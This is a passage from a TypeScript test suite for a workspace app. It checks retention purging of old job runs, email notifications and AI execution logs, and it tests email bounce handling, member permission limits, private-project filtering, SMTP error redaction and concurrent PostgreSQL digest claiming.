      expect((await work.updateTask(ctx.adminActor, doneOverdueTaskRes.data.task.id, {
        expectedVersion: doneOverdueTaskRes.data.task.version, completedAt: oldIso,
      })).ok).toBe(true);
    }
    const doneOverdueTaskId = doneOverdueTaskRes.ok
      ? doneOverdueTaskRes.data.task.id
      : ("" as TaskPublicId);

    await ctx.db.uow.run(async (repos) => {
      await repos.schedules.insertRunSlotIfAbsent({
        id: ctx.ids.next("sjr") as ScheduledJobRunId,
        jobId: healthyId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        slotKey: "old-slot",
        scheduledFor: oldIso,
        status: "succeeded",
        workerId: "wrk_1",
        resultJson: "{}",
        startedAt: oldIso,
        finishedAt: oldIso,
      });
      await repos.schedules.insertRunSlotIfAbsent({
        id: ctx.ids.next("sjr") as ScheduledJobRunId,
        jobId: healthyId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        slotKey: `due_overdue:${openOverdueTaskId}:2025-12-15`,
        scheduledFor: oldIso,
        status: "succeeded",
        workerId: "wrk_1",
        resultJson: "{}",
        startedAt: oldIso,
        finishedAt: oldIso,
      });
      await repos.schedules.insertRunSlotIfAbsent({
        id: ctx.ids.next("sjr") as ScheduledJobRunId,
        jobId: healthyId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        slotKey: `due_overdue:${doneOverdueTaskId}:2025-12-15`,
        scheduledFor: oldIso,
        status: "succeeded",
        workerId: "wrk_1",
        resultJson: "{}",
        startedAt: oldIso,
        finishedAt: oldIso,
      });
      const oldEmailId = ctx.ids.next("eml") as EmailNotificationId;
      await repos.notifications.enqueueIfAbsent({
        id: oldEmailId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        recipientUserId: ctx.memberId,
        kind: "mention",
        sourceEventId: ctx.ids.next("evt") as EventId,
        dedupeKey: "old-sent-1",
        taskId: null,
        commentId: null,
        approvalId: null,
        payloadJson: "{}",
        deliveryStatus: "pending",
        nextAttemptAt: oldIso,
        createdAt: oldIso,
      });
      await repos.notifications.claimNextImmediateBatch({
        workerId: "w",
        leaseToken: "tok-old-sent",
        nowIso: oldIso,
        leaseExpiresAt: "2026-01-01T00:05:00.000Z",
        limit: 5,
      });
      await repos.notifications.markSent({
        ids: [oldEmailId],
        leaseToken: "tok-old-sent",
        sentAt: oldIso,
        messageId: "<old@test>",
        updatedAt: oldIso,
      });
      await repos.ai.createExecutionLog({
        id: ctx.ids.next("air") as AiExecutionId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        actorUserId: ctx.adminId,
        purpose: "task_summary",
        model: "gpt-4o-mini",
        targetType: "task",
        targetId: "tsk_old",
        outcome: "succeeded",
        promptTokens: 5,
        completionTokens: 5,
        totalTokens: 10,
        estimatedCostMicros: 10,
        resultNoteId: null,
        resultProposalId: null,
        errorCode: null,
        leaseExpiresAt: null,
        createdAt: oldIso,
      });
      await repos.ai.createExecutionLog({
        id: ctx.ids.next("air") as AiExecutionId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        actorUserId: ctx.adminId,
        purpose: "task_summary",
        model: "gpt-4o-mini",
        targetType: "task",
        targetId: "tsk_active",
        outcome: "in_progress",
        promptTokens: 0,
        completionTokens: 0,
        totalTokens: 0,
        estimatedCostMicros: 0,
        resultNoteId: null,
        resultProposalId: null,
        errorCode: null,
        leaseExpiresAt: "2026-12-06T10:00:00.000Z",
        createdAt: oldIso,
      });
      await repos.ai.createProposal({
        id: ctx.ids.next("aip") as AiProposalId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        actorUserId: ctx.adminId,
        purpose: "task_summary",
        sourceType: "task",
        sourceId: "tsk_old",
        title: "Old Proposal",
        contentJson: "{}",
        status: "pending",
        savedNoteId: null,
        createdAt: oldIso,
      });
    });

    const retention = createRetentionPurgeUseCase({
      uow: ctx.db.uow,
      clock: ctx.clock,
    });
    const purgeRes = await retention.purge();
    // old-slot + done overdue marker purged; active open overdue marker preserved!
    expect(purgeRes.scheduledJobRunsPurged).toBe(2);
    expect(purgeRes.emailNotificationsPurged).toBe(1);
    expect(purgeRes.aiExecutionLogsPurged).toBe(1); // in_progress row preserved!
    expect(purgeRes.aiProposalsPurged).toBe(1);

    const remainingRuns = await ctx.db.uow.run((repos) =>
      repos.schedules.listRunsByJob(healthyId, 50),
    );
    expect(
      remainingRuns.some(
        (r) => r.slotKey === `due_overdue:${openOverdueTaskId}:2025-12-15`,
      ),
    ).toBe(true);
    expect(
      remainingRuns.some(
        (r) => r.slotKey === `due_overdue:${doneOverdueTaskId}:2025-12-15`,
      ),
    ).toBe(false);
  });

  it("P1-2 + P1-3: prevents stale-lease false hard-bounces, blocks member bounce self-reset, filters private project deliveries & redacts SMTP errors, and serializes PG digest claims", async () => {
    const ctx = await setupWorkspace();
    const nowIso = ctx.clock.now().toISOString();
    const work = createWorkUseCases({
      uow: ctx.db.uow,
      idGenerator: ctx.ids,
      clock: ctx.clock,
    });

    // Enqueue 1 immediate notification and simulate lease takeover mid-SMTP error
    const notifId = ctx.ids.next("eml") as EmailNotificationId;
    await ctx.db.uow.run((repos) =>
      repos.notifications.enqueueIfAbsent({
        id: notifId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        recipientUserId: ctx.memberId,
        kind: "mention",
        sourceEventId: ctx.ids.next("evt") as EventId,
        dedupeKey: "stale-lease-test",
        taskId: null,
        commentId: null,
        approvalId: null,
        payloadJson: JSON.stringify({ title: "Hello" }),
        deliveryStatus: "pending",
        nextAttemptAt: nowIso,
        createdAt: nowIso,
      }),
    );

    const staleTransport: EmailTransportPort = {
      async sendMail() {
        // Simulate lease expiring & another worker reclaiming and sending this row
        await ctx.db.uow.run(async (repos) => {
          const reclaimed = await repos.notifications.claimNextImmediateBatch({
            workerId: "worker-b",
            leaseToken: "tok-b",
            nowIso: "2026-12-06T09:10:00.000Z",
            leaseExpiresAt: "2026-12-06T09:15:00.000Z",
            limit: 5,
          });
          expect(reclaimed).toHaveLength(1);
          await repos.notifications.markSent({
            ids: [notifId],
            leaseToken: "tok-b",
            sentAt: "2026-12-06T09:10:01.000Z",
            messageId: "<sent-by-b@test>",
            updatedAt: "2026-12-06T09:10:01.000Z",
          });
        });
        const err = new Error("550 5.1.1 User unknown") as Error & {
          responseCode: number;
        };
        err.responseCode = 550;
        throw err;
      },
    };

    const procRes = await work.processEmailNotificationsOnce({
      workerId: "worker-a",
      transport: staleTransport,
      leaseMs: 60_000,
    });
    // Stale worker A must NOT record a bounce or increment bounced counter!
    expect(procRes.bounced).toBe(0);
    const prefsAfterStale = await work.getNotificationPreferences(
      ctx.memberActor,
      ctx.workspaceId,
    );
    expect(prefsAfterStale.ok).toBe(true);
    if (prefsAfterStale.ok) {
      expect(prefsAfterStale.data.preferences.deliveryStopped).toBe(false);
    }

    // P1-3: Hard bounce recorded by admin cannot be self-cleared by member
    const bounceRes = await work.recordEmailBounce(
      ctx.adminActor,
      ctx.workspaceId,
      {
        userId: ctx.memberId,
        reason: "550 Hard bounce smtp.internal:2525",
        permanent: true,
      },
    );
    expect(bounceRes.ok).toBe(true);

    const selfClearRes = await work.updateNotificationPreferences(
      ctx.memberActor,
      ctx.workspaceId,
      {
      expectedUpdatedAt: await work.getNotificationPreferences(ctx.memberActor, ctx.workspaceId).then(read => {
        if (!read.ok) throw new Error(read.code);
        return read.data.preferences.updatedAt;
      }), deliveryStopped: false },
    );
    expect(selfClearRes.ok).toBe(false);
    if (!selfClearRes.ok) {
      expect(selfClearRes.status).toBe(403);
    }

    // P1-3: listMyEmailDeliveries filters revoked private project rows and redacts raw SMTP errors for non-admin
    await ctx.db.uow.run(async (repos) => {
      await repos.notifications.enqueueIfAbsent({
        id: ctx.ids.next("eml") as EmailNotificationId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.privateProjectId,
        recipientUserId: ctx.memberId,
        kind: "mention",
        sourceEventId: ctx.ids.next("evt") as EventId,
        dedupeKey: "priv-hidden-1",
        taskId: null,
        commentId: null,
        approvalId: null,
        payloadJson: "{}",
        deliveryStatus: "pending",
        nextAttemptAt: nowIso,
        createdAt: nowIso,
      });
      await repos.notifications.enqueueIfAbsent({
        id: ctx.ids.next("eml") as EmailNotificationId,
        workspaceId: ctx.workspaceId,
        projectId: ctx.projectId,
        recipientUserId: ctx.memberId,
        kind: "mention",
        sourceEventId: ctx.ids.next("evt") as EventId,
        dedupeKey: "err-redact-1",
        taskId: null,
        commentId: null,
        approvalId: null,
        payloadJson: "{}",
        deliveryStatus: "pending",
        nextAttemptAt: nowIso,
        createdAt: nowIso,
      });
      const claimed = await repos.notifications.claimNextImmediateBatch({
        workerId: "w",
        leaseToken: "tok-err",
        nowIso,
        leaseExpiresAt: "2026-12-06T09:10:00.000Z",
        limit: 10,
      });
      const openItem = claimed.find((c) => c.dedupeKey === "err-redact-1")!;
      await repos.notifications.markRetryOrFailed({
        ids: [openItem.id],
        leaseToken: "tok-err",
        nextAttemptAt: nowIso,
        lastError: "ECONNREFUSED 10.20.30.40:587 internal-relay.corp",
        terminal: true,
        bounced: false,
        updatedAt: nowIso,
      });
      // Revoke member from private project
      await repos.projects.deleteMembership(ctx.privateProjectId, ctx.memberId);
    });

    const memberDeliveries = await work.listMyEmailDeliveries(
      ctx.memberActor,
      ctx.workspaceId,
      50,
    );
    expect(memberDeliveries.ok).toBe(true);
    if (memberDeliveries.ok) {
      expect(
        memberDeliveries.data.deliveries.some(
          (d) => d.projectId === ctx.privateProjectId,
        ),
      ).toBe(false);
      const errRow = memberDeliveries.data.deliveries.find(
        (d) => d.dedupeKey === "err-redact-1",
      );
      expect(errRow?.lastError).toBe("DELIVERY_FAILED");
      expect(errRow?.lastError).not.toContain("10.20.30.40");
    }

    // P1-2: Concurrent PostgreSQL digest claiming must never split one user's digest
    if (driver === "postgres") {
      await ctx.db.uow.run(async (repos) => {
        for (let i = 0; i < 3; i += 1) {
          await repos.notifications.enqueueIfAbsent({
            id: ctx.ids.next("eml") as EmailNotificationId,
            workspaceId: ctx.workspaceId,
            projectId: ctx.projectId,
            recipientUserId: ctx.adminId,
            kind: "mention",
            sourceEventId: ctx.ids.next("evt") as EventId,
            dedupeKey: `pg-digest-split-${i}`,
            taskId: null,
            commentId: null,
            approvalId: null,
            payloadJson: "{}",
            deliveryStatus: "digest_pending",
            nextAttemptAt: nowIso,
            createdAt: nowIso,
          });
        }
      });

      const [claim1, claim2] = await Promise.all([
        ctx.db.uow.run((repos) =>
          repos.notifications.claimNextDueDigestGroup({
            workerId: "pg-w1",
            leaseToken: "pg-tok-1",
            nowIso,
            leaseExpiresAt: "2026-12-06T09:10:00.000Z",
            limit: 10,
          }),
        ),
        ctx.db.uow.run((repos) =>
          repos.notifications.claimNextDueDigestGroup({
            workerId: "pg-w2",
            leaseToken: "pg-tok-2",
            nowIso,
            leaseExpiresAt: "2026-12-06T09:10:00.000Z",
            limit: 10,
          }),
        ),
      ]);
      const counts = [claim1.length, claim2.length].sort((a, b) => a - b);
      // One worker gets all 3 rows; the other gets 0 (never 2+1 split!)
      expect(counts).toEqual([0, 3]);
    }
  });
});
